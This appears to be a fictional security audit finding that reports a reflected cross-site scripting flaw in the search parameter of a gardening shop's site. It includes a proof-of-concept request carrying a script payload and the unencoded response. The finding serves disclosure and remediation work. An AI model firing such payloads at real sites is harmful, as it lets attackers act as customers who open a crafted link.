---
finding: OAFS-0062
finding_revision: 1
fictional: true
groups:
  - name: Product search
    risk: medium
    rationale: >-
      An attacker could act as any customer who opened a link, including changing the
      delivery address of an order.
    arrangement: single
    items:
      - type: http-endpoint
        values: {method: GET, path: /search, parameter: q, role: Any}
---

## Technical Details

The `q` parameter of `GET /search` was included in the response within the text of a heading. The application did not encode the value. The following request contained script:

```http
GET /search?q=%3Cscript%3Ealert(document.domain)%3C/script%3E HTTP/1.1
Host: garden.example.com
```

The response contained the script unchanged:

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8

<h1>Results for <script>alert(document.domain)</script></h1>
```

The script ran in Chromium 131 in the origin `https://garden.example.com`.
